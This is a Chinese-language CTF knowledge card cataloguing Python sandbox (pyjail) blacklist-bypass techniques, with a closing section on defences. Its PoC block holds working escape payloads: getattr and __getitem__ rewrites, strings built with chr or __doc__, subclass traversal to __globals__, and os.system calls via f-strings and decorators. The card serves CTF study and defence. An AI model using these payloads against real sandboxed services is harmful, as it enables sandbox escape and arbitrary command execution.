---
id: binary-pwn-sandbox-escape-pyjail-string-token-filter-bypass
title: pyjail 字符串/符号黑名单绕过原语：getattr/__getattribute__ 取属性、__getitem__/pop 替代 []、__doc__/chr/bytes/list+dict 造串、join/in/& 替代运算符
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-string-token-blacklist-bypass-primitives
aliases:
- pyjail 过滤绕过原语
- getattr 绕过属性名黑名单
- __getitem__ 替代中括号
- pop 替代中括号
- __doc__ 造字符串
- join 替代加号
- in 替代等号
- 装饰器替代括号
tags:
- python
- pyjail
- sandbox-escape
- blacklist
- getattr
- string-construction
- operator
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T22:45:18+08:00'
  notes: 已对照原文核对；getattr/__getattribute__/func_globals、__getitem__/pop、str 索引/chr/__doc__/bytes/list+dict、join/in/& 替代均取自原文；修正 PoC 中原文照抄的非法 str().join(a,b)（join 只收一个可迭代对象）为 str().join((a,b))；原文无具体题目打通，属原语映射卡
---

## 一句话结论

pyjail 的字符串黑名单只能拦住“字面量形式”的危险词：属性名可用 `getattr(obj,'__class__')`/`obj.__getattribute__('system')` 变成可拼接的字符串；`[]` 可用 `__getitem__()` 或 `pop()` 替代；引号可用 `str(obj)[i]`、`chr(n)`、`().__doc__[i]`、`bytes([...]).decode()`、`list(dict(name=1))` 构造；`+` 可用 `join`、`==` 用 `in`、`and/or` 用 `&/*/|` 替代，`()` 可用装饰器或 `enum.EnumMeta.__getitem__` 绕过——组合起来即可在关键字/符号过滤下拼出完整利用链。

## 原理

- **属性访问本质是字符串查表**：`obj.attr` 与 `getattr(obj,'attr')`、`obj.__getattribute__('attr')` 等价；`__getattr__` 只在属性不存在时兜底。把属性名写成可拼接字符串后，所有“按名字”的黑名单（`__class__`、`__globals__`、`system`）都可拆开/编码绕过。`func_globals` 还可直接替换 `__globals__`，`__mro__`/`__bases__`/`__base__` 三者可按对象类型互换。
- **下标与属性一样有协议入口**：`x[k]` 调用 `type(x).__getitem__(x,k)`，链式访问可用 `.__getitem__(k)` 完全替代 `[k]`；`list.pop(k)` 也能取出元素。禁 `[]` 不影响利用。
- **字符串可由解释器内已有文本构造**：`str(().__class__.__new__)` 得到包含 `'w'`、`'h'` 等字符的 repr，按索引拼接；`chr(n)` 按码点生成；`().__doc__` 是 docstring 文本可按索引取字符；`bytes([...]).decode()` 由字节表生成；`list(dict(whoami=1))[0]` 直接把变量名变成字符串（不能含空格）。
- **运算符可替换**：`a == b` 可用 `a in [b]` 表达；`or` 可用按位 `|`（或 `+`/`-` 组合）替代；`and` 可用 `&`/`*`；禁 `+` 时拼接用 `str().join((...))`；禁空格时用 `()`/`[]` 的分隔；禁 `()` 时用 `@decorator`（定义期调用）或 `enum.EnumMeta.__getitem__` 等隐式调用。
- **为什么成立**：过滤在文本层做子串匹配，而 Python 的语法与数据模型提供了大量等价写法（协议方法、反射、内建构造器），任何“只做字符串匹配”的黑名单都能被等价重写绕过。

## 触发条件

- pyjail 对源码做关键字/字符黑名单（如禁 `__class__`、`__globals__`、`[`、`]`、引号、`+`、数字、空格、`()` 等），但放行常规表达式语法与内建函数。
- 执行环境有可用的内建对象/函数（完整 builtins 或可经继承链恢复）。

## 利用步骤

1. 列出被过滤的字符/关键字（引号、方括号、点号、数字、运算符、空格、括号、`__class__` 等）。
2. 属性名：改用 `getattr(o,'__glo'+'bals__')` 或 `o.__getattribute__('__mro__')`；`__globals__`→`func_globals`。
3. 下标：`__getitem__(i)`/`pop(i)` 替代 `[i]`。
4. 字符串：按可用字符选择 `str(...)[i]`、`chr(n)`、`__doc__[i]`、`bytes([...]).decode()`、`list(dict(name=1))[0]`。
5. 运算符/语法：`join` 替代 `+`；`in` 替代 `==`；`|`/`&` 替代 or/and；`()` 用装饰器或 `enum.EnumMeta.__getitem__`；空格用括号/下标分隔。
6. 组合成完整链：`getattr(__import__(...),'system')(...)` 或子类遍历取 `__init__.__globals__`。

## PoC

```python
# 属性名过滤：getattr / __getattribute__ / func_globals
getattr({}, '__class__')
os.__getattribute__('system')('id')
''.__class__.__mro__[2].__subclasses__()[59].__init__.func_globals

# [] 被过滤：__getitem__ / pop 替代
''.__class__.__mro__.__getitem__(-1).__subclasses__().__getitem__(200)
''.__class__.__mro__.__getitem__(-1).__subclasses__().pop(200)

# 引号被过滤：str 索引 / chr / __doc__ / bytes / list+dict
str(().__class__.__new__)[21] + str(().__class__.__new__)[13]
chr(115) + chr(121) + chr(115) + chr(116) + chr(101) + chr(109)
().__doc__[19] + ().__doc__[86] + ().__doc__[19]
bytes([115, 121, 115, 116, 101, 109]).decode()
list(dict(whoami=1))[0]

# + 被过滤：join
str().join((().__doc__[19], ().__doc__[23]))

# 数字被过滤：len/bool/int 构造 0 与 1，再运算
len([])            # 0
len(list(dict(aa=()))[len([])])   # 2
0 ** 0             # 1

# 运算符替换：== -> in，or -> |，and -> &
(100 in [100]) | (1 in [1])
(100 in [100]) & (1 in [1])

# 禁 ()：装饰器（定义期调用）或 enum 隐式调用
@exec
@input
class X: pass
```

## 变体与关联

- 与库内 `binary-pwn-sandbox-escape-python-eval-filter-bypass`（Unicode/NFKC + exec/compile/海象）互补：该卡针对关键字黑名单，本篇是“字符与语法符号”层的等价重写原语。
- `chr`/`__doc__` 造串、`list+dict` 别名、`breakpoint` 交互等分别散见于 `pyjail-short-builtins-chr-open-whitelist`、`python-builtins-none-list-dict-alias`、`python-jail-breakpoint-pdb`；本篇把它们统一为“黑名单绕过映射表”。
- f-string 也可直接执行表达式：`f'{__import__("os").system("whoami")}'`，属于另一类“新攻击面”（见 AST JoinedStr 卡）。

## 检测与防御

- 不要依赖字符串黑名单：对输入做 AST 白名单校验（拒绝 Attribute/Subscript/Call 等组合）或禁止执行任意表达式。
- 若必须过滤，先 NFKC 规范化并对白名单字符集做正向限制（而不是黑名单），同时禁用 getattr/__getattribute__ 等反射入口与危险内建。
- 根本方案是进程级隔离（容器/seccomp/无文件系统权限），假设“攻击者总能重写等价语法”。
